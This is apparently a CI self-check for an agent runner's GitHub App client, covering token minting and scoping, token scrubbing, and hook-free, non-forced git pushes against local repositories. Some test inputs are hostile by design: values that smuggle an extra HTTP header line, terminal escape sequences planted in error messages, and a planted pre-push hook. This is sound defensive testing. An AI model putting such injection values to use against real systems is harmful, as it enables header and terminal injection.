/**
 * github-check.ts — the offline self-check of the runner's GitHub App client (github.ts, SMD-4087 cut 3b-1), with no
 * key of the App's and no network. CI runs it (`bun scripts/agent-runner/github-check.ts --self-check`). It covers:
 *
 *   - the JWT: RS256, verifiable by the key's public half, issued a minute back and good for nine;
 *   - the installation token: asked for this repo alone with the two write permissions, and refused unused when it
 *     comes back with more, with less, or for another repository; a refusal says GitHub's status and message, never
 *     the token;
 *   - the push: a real `git push` from a bare repository into a local one, of the one branch, with no tags and no
 *     hooks; the token in git's environment and in no argument; a second push answered as already there; a branch
 *     moved on the remote refused as final, never forced; a branch outside `agent/smd-<n>-<slug>` refused unpushed;
 *   - the draft PR: an open PR the App already opened from the branch is the answer (no second PR); a 422 whose PR
 *     turns up is the PR; no commits between, a bad base, or someone else's PR from the branch is final; any other
 *     422 and any other failure is retried, its words scrubbed of the token;
 *   - the bare repository: a config key past the allowlist, in any scope git reads, refused before a token is minted;
 *     replace refs and grafts off (gitEnv); no hook of the repository's run at the runner's fetch (LOCAL_GIT);
 *   - installationRepos, read with a metadata token for the whole installation, and checkGithubApp end to end on a
 *     stand-in GitHub and a fake gh;
 *   - the branch's deletion once its PR closed (cut 3b-3b): a real delete from the local remote, only while the branch
 *     is at the commit the PR closed on (git's lease), a branch someone pushed to since left, one already gone said so;
 *   - the reads of a published run (cut 3b-3b, `prReads`): the PR, who asks for changes, the App's PRs from a branch,
 *     and CI's runs on a commit, made with the read token or none, never the App's;
 *   - a rework round's (SMD-5327 PR 2b): the PR's head fetched by its id from a local remote and FETCH_HEAD checked;
 *     the round's push leased on the head it started from, refused where the branch moved, was reset or deleted since,
 *     or where the head doesn't descend from it (that before any token); and where the branch is on GitHub;
 *   - fetchMain keeping GitHub's main as GITHUB_MAIN_REF (SMD-5327 PR 2b): a symbolic ref planted there replaced,
 *     and the commit still given, marked not kept, when the ref's write fails or throws.
 *
 *   bun scripts/agent-runner/github-check.ts --self-check
 */

import { createVerify, generateKeyPairSync } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync, chmodSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gitEnv, type Fetch } from "./facts.ts";
import { DEFAULT_LIMITS, HOURS } from "./gates.ts";
import { fixtureGit } from "./fixture-git.ts";
import { branchFor } from "./record.ts";
import { gitRunner, LOCAL_GIT } from "./live-run.ts";
import { checkGithubApp } from "./setup.ts";
import { BAD_CONFIG, GITHUB_MAIN_REF, INSTALLATION_TOKEN, PEM_SHAPE, said, repoConfigProblems, PUSH_BRANCH, TOKEN_PERMISSIONS, appClient, appJwt, deleteCommand, deleteOutcome, fetchCommitCommand, pushRoundCommand, installationRepos, installationToken, prReads, pushCommand, pushOutcome, realGitSpawn, scrubToken, type App, type GitSpawn } from "./github.ts";

const NOW = Date.parse("2026-11-24T12:00:00Z");
/** A token in GitHub's stateless form (`ghs_<app id>_<JWT>`, about 520 characters, with `_`, `.` and `-`), which GitHub has minted since 2026. */
const TOKEN = `ghs_123456_eyJhbGciOiJSUzI1NiJ9.${"eyJpc3MiOiIxMjM0NTYifQ-_".repeat(18)}.${"c2lnbmF0dXJl".repeat(8)}`;
/** The legacy form, 40 characters. */
const LEGACY = `ghs_${"T0k3nL3gacy".repeat(3)}abc`;
const APP: App & { botLogin: string } = { appId: "123456", installationId: "7890", repo: "MHarris-SgyMd/OB1", botLogin: "ob1-agent-runner[bot]" };
const BRANCH = "agent/smd-1234-fix-the-thing";

type Sent = { url: string; init: RequestInit };
const json = (body: unknown, status = 200): Response => new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
const tokenAnswer = (over: Record<string, unknown> = {}): Response =>
  json({ token: TOKEN, expires_at: "2026-11-24T13:00:00Z", permissions: { ...TOKEN_PERMISSIONS, metadata: "read" }, repository_selection: "selected", repositories: [{ full_name: "MHarris-SgyMd/OB1" }], ...over }, 201);
const prRow = (over: Record<string, unknown> = {}) => ({ number: 901, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/901", user: { login: "ob1-agent-runner[bot]" }, head: { ref: BRANCH, repo: { full_name: "MHarris-SgyMd/OB1" } }, ...over });

/** A stand-in GitHub API: answers by route from `routes`, recording each request. */
function stubFetch(routes: (method: string, url: string, body: unknown) => Response | Promise<Response>): { fetch: Fetch; sent: Sent[] } {
  const sent: Sent[] = [];
  const fetch: Fetch = async (url, init = {}) => {
    sent.push({ url, init });
    const method = init.method ?? "GET";
    const body = typeof init.body === "string" ? JSON.parse(init.body) : undefined;
    return routes(method, url, body);
  };
  return { fetch, sent };
}

export async function selfCheck(): Promise<number> {
  let passed = 0;
  let failed = 0;
  const ok = (cond: unknown, what: string): void => {
    if (cond) passed++;
    else failed++;
    console.log(`  ${cond ? "✓" : "✗"} ${what}`);
  };
  const section = async (name: string, fn: () => void | Promise<void>): Promise<void> => {
    console.log(name);
    try {
      await fn();
    } catch (e) {
      failed++;
      console.log(`  ✗ ${name}: it threw (${String((e as Error)?.stack ?? (e as Error)?.message ?? e).slice(0, 300)})`);
    }
  };

  const { privateKey, publicKey } = generateKeyPairSync("rsa", { modulusLength: 2048, publicKeyEncoding: { type: "spki", format: "pem" }, privateKeyEncoding: { type: "pkcs1", format: "pem" } });
  const pkcs8 = generateKeyPairSync("rsa", { modulusLength: 2048, privateKeyEncoding: { type: "pkcs8", format: "pem" }, publicKeyEncoding: { type: "spki", format: "pem" } }).privateKey;
  const PEM = privateKey.trim();
  const tokenRoute = (method: string, url: string): Response | null =>
    method === "POST" && url === "https://api.github.com/app/installations/7890/access_tokens" ? tokenAnswer() : method === "DELETE" && url === "https://api.github.com/installation/token" ? new Response(null, { status: 204 }) : null;
  /** The requests that revoked a token, by the token they carried. */
  const revoked = (sent: Sent[]): string[] => sent.filter((x) => x.init.method === "DELETE" && x.url === "https://api.github.com/installation/token").map((x) => String((x.init.headers as Record<string, string>).Authorization).replace(/^Bearer /, ""));
  const mints = (sent: Sent[]): number => sent.filter((x) => x.init.method === "POST" && x.url.endsWith("/access_tokens")).length;

  await section("the key's shape, and the branches the runner pushes", () => {
    ok(PEM_SHAPE.test(PEM) && PEM_SHAPE.test(pkcs8.trim()), "a PKCS#1 key, as GitHub hands it out, and a PKCS#8 key are taken");
    ok(!PEM_SHAPE.test("ghp_" + "a".repeat(36)) && !PEM_SHAPE.test(`${PEM}\nX-Evil: 1`) && !PEM_SHAPE.test(PEM.replace("PRIVATE KEY-----\n", "PUBLIC KEY-----\n")), "a token, a key with a line after it, and a public key are refused");
    ok(PUSH_BRANCH.test(branchFor("SMD-4087", "Fix the thing")) && PUSH_BRANCH.test(BRANCH), "a branch record.ts names is one the runner pushes");
    ok(["main", "agent/smd-0-x", "agent/smd-12-", "agent/smd-12-x/../main", "refs/heads/agent/smd-1-x", "agent/smd-1-x:refs/tags/v1", "agent/smd-1-X", "v2.3.0", "agent/smd-1-x\n"].every((b) => !PUSH_BRANCH.test(b)), "main, a path out, a full ref, a refspec, upper case, a tag and a newline are refused");
  });

  await section("appJwt: RS256, verifiable, issued a minute back and good for nine", () => {
    const jwt = appJwt("123456", PEM, NOW);
    const [h, c, sig] = jwt.split(".");
    const dec = (s: string) => JSON.parse(Buffer.from(s.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8"));
    const head = dec(h);
    const claims = dec(c);
    ok(head.alg === "RS256" && head.typ === "JWT", "the header names RS256");
    ok(claims.iss === "123456" && claims.iat === NOW / 1000 - 60 && claims.exp - claims.iat === 540, "issued by the App, a minute back, for nine minutes");
    const v = createVerify("RSA-SHA256");
    v.update(`${h}.${c}`);
    ok(v.verify(publicKey, Buffer.from(sig.replace(/-/g, "+").replace(/_/g, "/"), "base64")), "the signature verifies with the key's public half");
    ok(!jwt.includes("=") && !jwt.includes("+") && !jwt.includes("/"), "base64url, unpadded");
  });

  await section("installationToken: asked for this repo alone, with the two write permissions", async () => {
    const f = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
    const t = await installationToken(f.fetch, APP, PEM, NOW);
    ok(t.ok && t.token === TOKEN, "a clean answer is the token");
    ok(TOKEN.length > 500 && INSTALLATION_TOKEN.test(TOKEN) && INSTALLATION_TOKEN.test(LEGACY), "the stateless form (over 500 characters, with _ . -) and the legacy 40 are both tokens");
    ok(!INSTALLATION_TOKEN.test("ghp_" + "a".repeat(40)) && !INSTALLATION_TOKEN.test(`${LEGACY}\r\nX-Evil: 1`) && !INSTALLATION_TOKEN.test(`${LEGACY} x`) && !INSTALLATION_TOKEN.test("ghs_" + "a".repeat(5000)), "another kind of token, one with a header line after it, a space, or 5,000 characters is not");
    const req = f.sent[0];
    const body = JSON.parse(String(req.init.body));
    ok(f.sent.length === 1 && req.init.method === "POST" && req.url === "https://api.github.com/app/installations/7890/access_tokens", "one POST to the installation's access_tokens");
    ok(JSON.stringify(body) === JSON.stringify({ repositories: ["OB1"], permissions: { contents: "write", pull_requests: "write" } }), "it asks for this repo alone, contents and pull_requests write, nothing else");
    const auth = (req.init.headers as Record<string, string>).Authorization;
    ok(auth.startsWith("Bearer ") && auth.slice(7).split(".").length === 3, "the JWT goes in the Authorization header");
    ok(req.init.redirect === "manual" && (req.init as { verbose?: boolean }).verbose === false, "no redirect followed, no headers logged (SAFE_REQUEST)");
  });

  await section("installationToken: a token with more, with less, or for another repo is refused unused", async () => {
    const answer = async (r: Response) => installationToken(stubFetch(() => r).fetch, APP, PEM, NOW);
    const cases: [string, Response, string][] = [
      ["workflows", tokenAnswer({ permissions: { ...TOKEN_PERMISSIONS, metadata: "read", workflows: "write" } }), "more: workflows: write"],
      ["administration", tokenAnswer({ permissions: { ...TOKEN_PERMISSIONS, metadata: "read", administration: "read" } }), "more: administration: read"],
      ["metadata write", tokenAnswer({ permissions: { ...TOKEN_PERMISSIONS, metadata: "write" } }), "more: metadata: write"],
      ["no pull_requests", tokenAnswer({ permissions: { contents: "write", metadata: "read" } }), "missing: pull_requests"],
      ["contents read", tokenAnswer({ permissions: { contents: "read", pull_requests: "write" } }), "contents: read"],
      ["no permissions", tokenAnswer({ permissions: null }), "(none listed)"],
    ];
    for (const [what, res, says] of cases) {
      const t = await answer(res);
      ok(!t.ok && t.detail.includes(says) && t.detail.includes("refused unused") && !t.detail.includes(TOKEN), `${what}: refused, saying ${JSON.stringify(says)}, the token unshown`);
    }
    const f = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : tokenAnswer({ permissions: { ...TOKEN_PERMISSIONS, workflows: "write" } })));
    await installationToken(f.fetch, APP, PEM, NOW);
    ok(revoked(f.sent).join() === TOKEN, "a token refused for its permissions is revoked, not left for its hour");
    const g = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : tokenAnswer({ repositories: [{ full_name: "someone/OB1" }] })));
    await installationToken(g.fetch, APP, PEM, NOW);
    ok(revoked(g.sent).join() === TOKEN, "a token refused for its repository is revoked too");
    const future = `ghs_${"f".repeat(5000)}`;
    const h = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : tokenAnswer({ token: future })));
    const t3 = await installationToken(h.fetch, APP, PEM, NOW);
    ok(!t3.ok && revoked(h.sent).join() === future && !t3.detail.includes("fffff"), "a ghs_ token of a shape this code doesn't know is revoked before it is refused, and not shown");
    const two = await answer(tokenAnswer({ repositories: [{ full_name: "MHarris-SgyMd/OB1" }, { full_name: "MHarris-SgyMd/other" }] }));
    const other = await answer(tokenAnswer({ repositories: [{ full_name: "someone/OB1" }] }));
    const none = await answer(tokenAnswer({ repositories: undefined }));
    ok([two, other, none].every((t) => !t.ok && t.detail.includes("MHarris-SgyMd/OB1 alone")), "two repositories, another one, or none listed: refused");
    const shape = await answer(tokenAnswer({ token: "ghp_notaninstallationtoken0000000000000000" }));
    ok(!shape.ok && shape.detail.includes("expected shape") && !shape.detail.includes("ghp_"), "a token of another shape is refused, unshown");
  });

  await section("installationToken: GitHub's refusals and a broken transport come back as words, never thrown", async () => {
    const r401 = await installationToken(stubFetch(() => json({ message: "A JSON web token could not be decoded", documentation_url: "x" }, 401)).fetch, APP, PEM, NOW);
    ok(!r401.ok && r401.detail === "GitHub answered 401 (minting an installation token): A JSON web token could not be decoded", "a 401 says the status and GitHub's message");
    const html = await installationToken(stubFetch(() => new Response("<html>secret-ish</html>", { status: 502 })).fetch, APP, PEM, NOW);
    ok(!html.ok && html.detail === "GitHub answered 502 (minting an installation token)", "a body that isn't JSON is not quoted");
    const notJson = await installationToken(stubFetch(() => new Response("nope", { status: 201 })).fetch, APP, PEM, NOW);
    ok(!notJson.ok && notJson.detail.includes("isn't a JSON object"), "a 201 that isn't JSON is refused");
    const thrown = await installationToken(async () => { throw new Error("getaddrinfo ENOTFOUND api.github.com"); }, APP, PEM, NOW);
    ok(!thrown.ok && thrown.detail.includes("ENOTFOUND"), "a transport failure is a result");
    const badKey = await installationToken(stubFetch(() => tokenAnswer()).fetch, APP, "-----BEGIN RSA PRIVATE KEY-----\nAAAA\n-----END RSA PRIVATE KEY-----", NOW);
    ok(!badKey.ok && badKey.detail.includes("couldn't sign"), "a key that can't sign is said, and nothing is sent");
  });

  await section("hostile answers: values whose String() throws, a token with a line end, GitHub's words with escapes", async () => {
    const hostile = { toString: () => { throw new Error("No default value"); } };
    // These answers skip the parser, so each hostile value reaches the code's own reads as itself (JSON would turn it into {}).
    const f = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : ({ status: 201, json: async () => ({ token: TOKEN, permissions: { ...TOKEN_PERMISSIONS, metadata: "read" }, repositories: [hostile] }) } as unknown as Response)));
    const a = await installationToken(f.fetch, APP, PEM, NOW);
    ok(!a.ok && revoked(f.sent).join() === TOKEN, "a repositories entry whose String() throws is refused and the token revoked, not thrown");
    const g = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : ({ status: 201, json: async () => ({ token: TOKEN, permissions: { ...TOKEN_PERMISSIONS, admin: hostile }, repositories: [{ full_name: "MHarris-SgyMd/OB1" }] }) } as unknown as Response)));
    let threw = false;
    let b: Awaited<ReturnType<typeof installationToken>> | null = null;
    try {
      b = await installationToken(g.fetch, APP, PEM, NOW);
    } catch {
      threw = true;
    }
    ok(!threw && b !== null && !b.ok && revoked(g.sent).join() === TOKEN, "a permission value whose String() throws: refused, revoked, never thrown");
    const trap = new Proxy({}, { ownKeys: () => { throw new Error("trap"); } });
    const p = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : ({ status: 201, json: async () => ({ token: TOKEN, permissions: trap, repositories: [{ full_name: "MHarris-SgyMd/OB1" }] }) } as unknown as Response)));
    let threw2 = false;
    let d: Awaited<ReturnType<typeof installationToken>> | null = null;
    try {
      d = await installationToken(p.fetch, APP, PEM, NOW);
    } catch {
      threw2 = true;
    }
    ok(!threw2 && d !== null && !d.ok && d.detail.includes("couldn't be read") && revoked(p.sent).join() === TOKEN, "permissions that throw when read: the token revoked, a result, never a throw");
    const h = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : tokenAnswer({ token: `${TOKEN}\n` })));
    const c = await installationToken(h.fetch, APP, PEM, NOW);
    ok(!c.ok && revoked(h.sent).join() === TOKEN, "a token with a stray line end is refused, and revoked as itself");
    const esc = await installationToken(stubFetch(() => json({ message: `bad \x1b[2J\x1b]0;title\x07 ${TOKEN.slice(0, 120)}\n✓ fake` }, 401)).fetch, APP, PEM, NOW);
    ok(!esc.ok && !/[\x1b\x07\n]/.test(esc.detail) && esc.detail.includes("<U+001B>"), "GitHub's words show escapes as <U+XXXX> and no line break");
    const perm = await installationToken(stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : tokenAnswer({ permissions: { ...TOKEN_PERMISSIONS, [`x\x1b[31m${TOKEN}`]: "write" } }))).fetch, APP, PEM, NOW);
    ok(!perm.ok && !perm.detail.includes("\x1b") && !perm.detail.includes(TOKEN.slice(4, 24)), "a permission key carrying escapes and the token shows neither");
    const legacyTail = `${"x".repeat(25)}${LEGACY.slice(4)}`;
    const lv = await installationToken(stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : tokenAnswer({ token: LEGACY, permissions: { ...TOKEN_PERMISSIONS, admin: legacyTail } }))).fetch, APP, PEM, NOW);
    ok(!lv.ok && !lv.detail.includes(LEGACY.slice(4, 24)), "a permission value carrying the token's tail past its cut is scrubbed before it is cut");
    ok(said(hostile) === "(a value that can't be shown)" && said("a\nb") === "a b", "said: a value whose String() throws, and a line break");
  });

  await section("scrubToken: the token, its basic-auth form and any other GitHub token", () => {
    const basic = Buffer.from(`x-access-token:${TOKEN}`).toString("base64");
    const other = TOKEN.replace("123456", "654321");
    // Three lengths, so base64 pads by 0, 1 and 2 somewhere among them.
    for (const tok of [TOKEN, `${TOKEN}a`, `${TOKEN}ab`]) {
      for (const raw of [`x-access-token:${tok}`, tok]) {
        const b64 = Buffer.from(raw).toString("base64");
        const forms = [b64, b64.replace(/=+$/, ""), Buffer.from(raw).toString("base64url")];
        ok(Buffer.from(raw).toString("base64url") === b64.replace(/=+$/, ""), "a token's characters never make + or / in base64, so its url-safe form is its unpadded one");
        ok(forms.every((x) => !scrubToken(`< ${x}>`, tok).includes(x.slice(0, 40))), `base64 of ${raw.startsWith("x-") ? "the basic-auth form" : "the token alone"} (pad ${(3 - (raw.length % 3)) % 3}), padded and unpadded, is scrubbed`);
      }
    }
    ok(!scrubToken(`tail ${TOKEN.slice(4)} end`, TOKEN).includes(TOKEN.slice(4, 44)), "the token's tail past ghs_ is scrubbed");
    ok(["x", "9", "%3A", "TOKEN_"].every((pre) => !scrubToken(`${pre}${other}`, null).includes(other.slice(4, 30))), "another GitHub token right after a letter, a digit or an encoded colon is masked too");
    const s = scrubToken(`a ${TOKEN} b AUTHORIZATION: basic ${basic} c ghp_${"x".repeat(36)} d github_pat_${"y_".repeat(15)} e ${other} f`, TOKEN);
    ok(!s.includes(TOKEN) && !s.includes(basic) && !s.includes("ghp_x") && !s.includes("github_pat_y") && !s.includes("eyJ"), "none of them is left, another stateless token's JWT part included");
  });

  await section("pushCommand: the token in git's environment, in no argument; one refspec, no tags, no hooks, no force", () => {
    const c = pushCommand({ bareRepo: "/r/repo.git", remote: "https://github.com/MHarris-SgyMd/OB1.git", branch: BRANCH, commit: "c".repeat(40), token: TOKEN, home: "/h" });
    ok(!c.argv.join(" ").includes(TOKEN) && !c.argv.join(" ").includes("x-access-token"), "no argument carries the token");
    ok(c.env.GIT_CONFIG_COUNT === "1" && c.env.GIT_CONFIG_KEY_0 === "http.https://github.com/.extraheader" && c.env.GIT_CONFIG_VALUE_0 === `AUTHORIZATION: basic ${Buffer.from(`x-access-token:${TOKEN}`).toString("base64")}`, "the token is an extraheader scoped to https://github.com/, in the environment");
    ok(c.argv.at(-1) === `${"c".repeat(40)}:refs/heads/${BRANCH}` && c.argv.at(-2) === "https://github.com/MHarris-SgyMd/OB1.git", "one explicit refspec, the gated commit to the branch, to the remote named");
    ok(["--no-verify", "--no-follow-tags", "core.hooksPath=/dev/null", "protocol.allow=never", "credential.helper=", "http.followRedirects=false"].every((a) => c.argv.includes(a)), "hooks off, no tags, https only, no credential helper, no redirect");
    ok(!c.argv.some((a) => a === "--force" || a === "-f" || a === "--tags" || a === "--mirror" || a === "--all" || a.startsWith("+")), "no force, no tags, no mirror");
    ok(c.env.GIT_CONFIG_GLOBAL === "/dev/null" && c.env.GIT_CONFIG_NOSYSTEM === "1" && c.env.HOME === "/h", "no config of the maintainer's");
  });

  await section("pushOutcome: GitHub's own refusal is final; a remote failure is retried", () => {
    const ref = `refs/heads/${BRANCH}:refs/heads/${BRANCH}`;
    const remote = pushOutcome({ code: 1, stdout: `!\t${ref}\t[remote rejected] (refusing to allow a GitHub App to create or update workflow without workflows permission)\n`, stderr: "" }, BRANCH);
    ok(!remote.ok && remote.final && remote.detail.includes("workflows permission"), "a remote rejection (a workflow file, a ruleset) is final, in GitHub's words");
    const failure = pushOutcome({ code: 1, stdout: `!\t${ref}\t[remote failure] (remote failed to report status)\n`, stderr: "" }, BRANCH);
    ok(!failure.ok && !failure.final, "a remote failure is retried");
    const ise = pushOutcome({ code: 1, stdout: `!\t${ref}\t[remote rejected] (Internal Server Error)\n`, stderr: "" }, BRANCH);
    ok(!ise.ok && !ise.final && ise.detail.startsWith("the push failed"), "GitHub's passing error, though rejected remotely, is retried, said as a failure");
    for (const words of ["(operation timed out)", "(please try again)", "(temporarily unavailable)"]) {
      const r = pushOutcome({ code: 1, stdout: `!\t${ref}\t[remote rejected] ${words}\n`, stderr: "" }, BRANCH);
      ok(!r.ok && !r.final, `a remote rejection saying ${words} is retried`);
    }
    const nonff = pushOutcome({ code: 1, stdout: `!\t${ref}\t[rejected] (fetch first)\n`, stderr: "" }, BRANCH);
    ok(!nonff.ok && nonff.final && nonff.detail.startsWith("the push was rejected"), "a non-fast-forward is final, and said as git's rejection, not GitHub's");
    // SMD-5327 PR 2c-3a: a lease git found stale is marked, so a round tells it from GitHub's refusal; nothing else is.
    const stale = pushOutcome({ code: 1, stdout: `!\t${ref}\t[rejected] (stale info)\n`, stderr: "" }, BRANCH);
    const ruleset = pushOutcome({ code: 1, stdout: `!\t${ref}\t[remote rejected] (push declined due to repository rule violations)\n`, stderr: "" }, BRANCH);
    ok(!stale.ok && stale.final && stale.stale === true && stale.detail.startsWith("the push was rejected") && !nonff.ok && nonff.stale === undefined && !ruleset.ok && ruleset.final && ruleset.stale === undefined && ruleset.workflow === undefined, "a lease git found stale is final and marked `stale`; a non-fast-forward and a ruleset's refusal are not (SMD-5327 PR 2c-3a)");
  });

  await section("pushOutcome: GitHub's refusal of a workflow file the App may not write is marked, and no other refusal is (SMD-5306)", () => {
    const ref = `refs/heads/${BRANCH}:refs/heads/${BRANCH}`;
    const line = (words: string) => pushOutcome({ code: 1, stdout: `To https://github.com/o/r.git\n!\t${ref}\t${words}\nDone\n`, stderr: "" }, BRANCH);
    // GitHub's words as the SMD-5097 run's push got them, 2026-12-14.
    const seen = line("[remote rejected] (refusing to allow a GitHub App to create or update workflow `.github/workflows/brain-checks.yml` without `workflows` permission)");
    ok(!seen.ok && seen.final && seen.workflow === true && seen.detail.includes("brain-checks.yml"), "GitHub's words for a workflow file are final and marked `workflow`, the file named in the detail");
    const ruleset = line("[remote rejected] (push declined due to repository rule violations)");
    ok(!ruleset.ok && ruleset.final && !("workflow" in ruleset), "a ruleset's refusal is final, not marked");
    const local = line("[rejected] (refusing to allow a GitHub App to create or update workflow `x.yml` without `workflows` permission)");
    ok(!local.ok && local.final && !("workflow" in local), "the words after git's own `[rejected]` are not GitHub's refusal, so not marked");
    for (const file of ["pr-timeout.yml", "retry-unavailable.yml", "temporarily-off.yml"]) {
      const named = line(`[remote rejected] (refusing to allow a GitHub App to create or update workflow \`.github/workflows/${file}\` without \`workflows\` permission)`);
      ok(!named.ok && named.final && named.workflow === true && named.detail.startsWith("GitHub refused the push"), `a workflow named ${file}, whose name holds words of a passing error, is still final and marked`);
    }
    const passing = line("[remote rejected] (Internal Server Error)");
    ok(!passing.ok && !passing.final && !("workflow" in passing), "GitHub's passing error is still retried, not marked");
    const quoted = line("[remote rejected] (hook declined: refusing to allow a GitHub App to create or update workflow)");
    ok(!quoted.ok && quoted.final && !("workflow" in quoted), "the words anywhere but first in GitHub's reason are not its refusal");
  });

  await section("pushOutcome: pushed, already there, refused (final), or failed (retry)", () => {
    const ref = `refs/heads/${BRANCH}:refs/heads/${BRANCH}`;
    const out = (flag: string, code = 0, stderr = "") => ({ code, stdout: `To x\n${flag}\t${ref}\t[note]\nDone\n`, stderr });
    ok(pushOutcome(out("*"), BRANCH).ok && pushOutcome(out(" "), BRANCH).ok && pushOutcome(out("="), BRANCH).ok, "a new branch, a fast-forward and up to date are pushed");
    const rej = pushOutcome(out("!", 1), BRANCH);
    ok(!rej.ok && rej.final, "a rejection is final");
    const forced = pushOutcome(out("+"), BRANCH);
    const forcedLate = pushOutcome(out("+", 1), BRANCH);
    ok(!forced.ok && forced.final && forced.overwritten === true && forced.detail.includes("overwritten") && !forcedLate.ok && forcedLate.final && forcedLate.overwritten === true, "a forced update is never read as a push the runner made: it is final and says the branch was overwritten, whatever git's exit (review pass 1; it was a failure to retry)");
    ok(!("overwritten" in rej) && !("overwritten" in pushOutcome({ code: 128, stdout: "", stderr: "fatal" }, BRANCH)), "no other outcome says overwritten");
    const down = pushOutcome({ code: 128, stdout: "", stderr: "fatal: unable to access 'https://github.com/…': Could not resolve host" }, BRANCH);
    ok(!down.ok && !down.final && down.detail.includes("exited 128") && down.detail.includes("Could not resolve host"), "git failing before any ref is a retry, with git's words");
    const otherRef = pushOutcome({ code: 0, stdout: `*\trefs/heads/x:refs/heads/x\t[new branch]\n`, stderr: "" }, BRANCH);
    ok(!otherRef.ok, "a line for another ref doesn't count");
  });

  await section("realGitSpawn: runs /usr/bin/git from no repository", async () => {
    const r = await realGitSpawn(["--version"], { PATH: "/usr/bin:/bin", HOME: tmpdir() });
    ok(r.code === 0 && r.stdout.startsWith("git version"), "git answers its version");
  });

  const root = mkdtempSync(join(tmpdir(), "github-check-"));
  try {
    const git = fixtureGit();
    const sh = (args: string[], cwd?: string): string => {
      const r = Bun.spawnSync([git, ...args], { cwd, env: { PATH: "/usr/bin:/bin", HOME: root, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" }, stdout: "pipe", stderr: "pipe" });
      if (r.exitCode !== 0) throw new Error(`git ${args.join(" ")}: ${r.stderr.toString()}`);
      return r.stdout.toString().trim();
    };
    const work = join(root, "work");
    const source = join(root, "source.git");
    const target = join(root, "target.git");
    const home = join(root, "home");
    mkdirSync(home);
    sh(["init", "-q", "-b", "main", work]);
    writeFileSync(join(work, "a.txt"), "a\n");
    sh(["add", "a.txt"], work);
    sh(["commit", "-q", "-m", "base"], work);
    sh(["checkout", "-q", "-b", BRANCH], work);
    writeFileSync(join(work, "b.txt"), "b\n");
    sh(["add", "b.txt"], work);
    sh(["commit", "-q", "-m", "the work"], work);
    sh(["tag", "v9.9.9"], work);
    sh(["clone", "-q", "--bare", work, source]);
    sh(["init", "-q", "--bare", target]);
    // A pre-push hook in the source would run on a push with hooks on: it must not.
    const marker = join(root, "pre-push-ran");
    mkdirSync(join(source, "hooks"), { recursive: true });
    writeFileSync(join(source, "hooks", "pre-push"), `#!/bin/sh\ntouch ${marker}\n`);
    chmodSync(join(source, "hooks", "pre-push"), 0o755);
    const tip = sh(["rev-parse", BRANCH], source);
    // The local remote is a path: the self-check alone allows git's file transport, after GIT_SAFE's https-only.
    const seen: { argv: string[]; env: Record<string, string> }[] = [];
    const localGit: GitSpawn = async (argv, env) => {
      seen.push({ argv, env });
      const p = Bun.spawn([git, "-c", "protocol.file.allow=always", ...argv], { cwd: "/", env, stdout: "pipe", stderr: "pipe" });
      const [stdout, stderr] = await Promise.all([new Response(p.stdout).text(), new Response(p.stderr).text()]);
      return { code: (await p.exited) ?? -1, stdout, stderr };
    };
    const mintRoute = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
    const client = appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: source, home, remote: target, now: () => NOW });

    await section("pushBranch: a real push of the one branch, no tags, no hooks; again is already there", async () => {
      const r = await client.pushBranch({ branch: BRANCH, commit: tip });
      ok(r.ok, "the push lands");
      ok(sh(["rev-parse", BRANCH], target) === tip, "the target has the branch at the run's commit");
      ok(sh(["tag", "-l"], target) === "" && sh(["for-each-ref", "--format=%(refname)"], target) === `refs/heads/${BRANCH}`, "no tag and no other branch went with it");
      ok(!existsSync(marker), "the source's pre-push hook did not run");
      const pushes = seen.filter((x) => x.argv.includes("push"));
      ok(pushes.length === 1 && seen.every((x) => !x.argv.join(" ").includes(TOKEN)) && pushes[0].env.GIT_CONFIG_VALUE_0.includes(Buffer.from(`x-access-token:${TOKEN}`).toString("base64")), "the token went in git's environment alone");
      ok(mints(mintRoute.sent) === 1 && revoked(mintRoute.sent).join() === TOKEN, "one token was minted for the push, and revoked once it was done");
      const again = await client.pushBranch({ branch: BRANCH, commit: tip });
      ok(again.ok, "a second push of the same commit is already there, not an error");
    });

    await section("pushBranch: the gated commit is what is pushed, whatever the branch ref holds by then", async () => {
      const moved = join(root, "moved-source.git");
      sh(["clone", "-q", "--bare", source, moved]);
      const base = sh(["rev-parse", `${BRANCH}~1`], moved);
      sh(["-C", moved, "update-ref", `refs/heads/${BRANCH}`, base]);
      const fresh = join(root, "pinned-target.git");
      sh(["init", "-q", "--bare", fresh]);
      const r = await appClient({ app: APP, pem: PEM, fetch: mintRoute.fetch, git: localGit, bareRepo: moved, home, remote: fresh, now: () => NOW }).pushBranch({ branch: BRANCH, commit: tip });
      ok(r.ok && sh(["rev-parse", BRANCH], fresh) === tip, "the branch ref moved back a commit; the gated commit went all the same");
      const bad = await client.pushBranch({ branch: BRANCH, commit: BRANCH });
      ok(!bad.ok && bad.final === true && bad.detail.includes("full commit id"), "a commit that isn't a full id (a ref name) is refused");
    });

    await section("pushBranch: a push that stops before it runs says so (unsent), and one that ran doesn't", async () => {
      const noToken = appClient({ app: APP, pem: PEM, fetch: stubFetch(() => json({ message: "This installation has been suspended" }, 403)).fetch, git: localGit, bareRepo: source, home, remote: target, now: () => NOW });
      const r = await noToken.pushBranch({ branch: BRANCH, commit: tip });
      ok(!r.ok && r.unsent === true && r.final !== true, "no token (the App suspended): not pushed, and said so, for the live run to say the branch wasn't pushed");
